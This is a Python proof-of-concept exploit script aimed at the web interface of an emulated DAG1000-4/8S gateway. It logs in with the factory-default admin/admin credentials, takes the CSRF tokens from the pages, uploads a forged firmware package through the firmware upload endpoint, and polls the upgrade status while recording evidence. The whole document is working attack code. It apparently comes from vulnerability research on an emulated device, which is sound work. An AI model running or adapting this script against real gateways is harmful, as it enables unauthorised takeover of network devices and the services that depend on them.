#!/usr/bin/env python3
"""poc_upload.py <port443> <poc.tar.gz> <evidence_dir>

Remote attack against the emulated DAG1000-4/8S web UI (HTTPS, host loopback forward):
  1. GET  /Login.htm                 -> csrfToken            (unauthenticated)
  2. POST /goform/IADIdentityAuth    -> admin session        (factory default admin/admin)
  3. GET  /FirmwareUpload.htm        -> csrfToken of the session
  4. POST /goform/HttpPackageUpload  -> multipart csrfToken + PackageFile=<forged package>
  5. GET  /UpgradeStatus.htm         -> poll until upgrade_succ / upgrade_fail*
Every request and response (headers + body prefix) is logged to <evidence_dir>/http.log.
"""
import hashlib, http.client, re, ssl, sys, time, uuid

port, poc, ev = int(sys.argv[1]), sys.argv[2], sys.argv[3]
log = open(ev + '/http.log', 'a')
ctx = ssl._create_unverified_context()
cookie = ['']
host = '127.0.0.1:%d' % port


def req(method, path, body=None, headers=None, note=''):
    h = {'Host': '192.168.0.1', 'Connection': 'close'}
    if cookie[0]:
        h['Cookie'] = cookie[0]   # the composite cookie value exactly as set by the device
    h.update(headers or {})
    c = http.client.HTTPSConnection('127.0.0.1', port, context=ctx, timeout=20)
    c.request(method, path, body=body, headers=h)
    r = c.getresponse()
    data = r.read()
    c.close()
    sc = r.getheader('Set-Cookie')
    if sc:
        cookie[0] = sc.split(';')[0]
    print('\n### %s %s%s' % (method, path, ('  # ' + note) if note else ''), file=log)
    for k, v in h.items():
        if k.lower() != 'cookie':
            print('> %s: %s' % (k, v), file=log)
    if cookie[0]:
        print('> Cookie: %s' % cookie[0][:60] + '...', file=log)
    if body is not None and isinstance(body, str) and len(body) < 400:
        print('> [body] %s' % body, file=log)
    if body is not None and not (isinstance(body, str) and len(body) < 400):
        print('> [body] %d bytes, sha256 %s' % (len(body), hashlib.sha256(body).hexdigest()), file=log)
    print('< HTTP/%s %d %s' % (r.version / 10, r.status, r.reason), file=log)
    for k, v in r.getheaders():
        print('< %s: %s' % (k, v), file=log)
    print('< [body] %d bytes, sha256 %s' % (len(data), hashlib.sha256(data).hexdigest()), file=log)
    head = data[:600].decode('latin1')
    for line in head.splitlines()[:14]:
        print('< %s' % line.strip()[:200], file=log)
    log.flush()
    return r.status, dict(r.getheaders()), data


def token(html):
    # the token of the login/upload form (last one rendered in the page); every <% EtgGetRandomkey() %>
    # renders a different value
    m = re.findall(rb'name="csrfToken" value="([^"]*)"', html)
    return m[-1].decode() if m else None


st, hdr, body = req('GET', '/Login.htm', note='step 1: get CSRF token')
t1 = token(body)
print('Login.htm: status %d, csrfToken=%r' % (st, t1))
hexuser = 'h' + b'admin'.hex()
st, hdr, body = req('POST', '/goform/IADIdentityAuth',
                    body='csrfToken=%s&username=%s&password=%s' % (t1, hexuser, hexuser),
                    headers={'Content-Type': 'application/x-www-form-urlencoded', 'Referer': 'https://192.168.0.1/Login.htm'},
                    note='step 2: login with factory default admin/admin (h+hex encoding as in Login.htm)')
print('IADIdentityAuth: status %d Location=%s' % (st, hdr.get('Location')))
if 'ReLogin' in (hdr.get('Location') or ''):
    print('LOGIN FAILED (redirect to ReLogin.htm)'); sys.exit(3)
st, hdr, body = req('GET', '/FirmwareUpload.htm', note='step 3: open the firmware upload page with the session')
t2 = token(body)
print('FirmwareUpload.htm: status %d, bytes %d, csrfToken=%r' % (st, len(body), t2))
blob = open(poc, 'rb').read()
boundary = '----B08PoC' + uuid.uuid4().hex[:12]
mp = (('--%s\r\nContent-Disposition: form-data; name="csrfToken"\r\n\r\n%s\r\n' % (boundary, t2 or t1)).encode()
      + ('--%s\r\nContent-Disposition: form-data; name="PackageFile"; filename="Package02831314_1797823645.tar.gz"\r\n'
         'Content-Type: application/gzip\r\n\r\n' % boundary).encode() + blob + ('\r\n--%s--\r\n' % boundary).encode())
t0 = time.time()
st, hdr, body = req('POST', '/goform/HttpPackageUpload', body=mp,
                    headers={'Content-Type': 'multipart/form-data; boundary=%s' % boundary,
                             'Referer': 'https://192.168.0.1/FirmwareUpload.htm'},
                    note='step 4: upload the forged package (sha256 %s) as PackageFile' % hashlib.sha256(blob).hexdigest())
print('HttpPackageUpload: status %d, %d bytes sent, response %d bytes in %.1fs' % (st, len(mp), len(body), time.time() - t0))
result = None
for i in range(30):
    st, hdr, body = req('GET', '/UpgradeStatus.htm', note='step 5: poll the upgrade status')
    txt = body.decode('latin1').strip()
    print('UpgradeStatus.htm [%d]: %r' % (i, txt[:60].replace('\n', ' ')))
    if 'Login.htm' in hdr.get('Location', ''):
        print('not authenticated'); break
    if 'upgrade_succ' in txt or 'upgrade_fail' in txt:
        result = txt
        break
    time.sleep(3)
print('FINAL:', result)
log.write('\nFINAL: %r\n' % result)
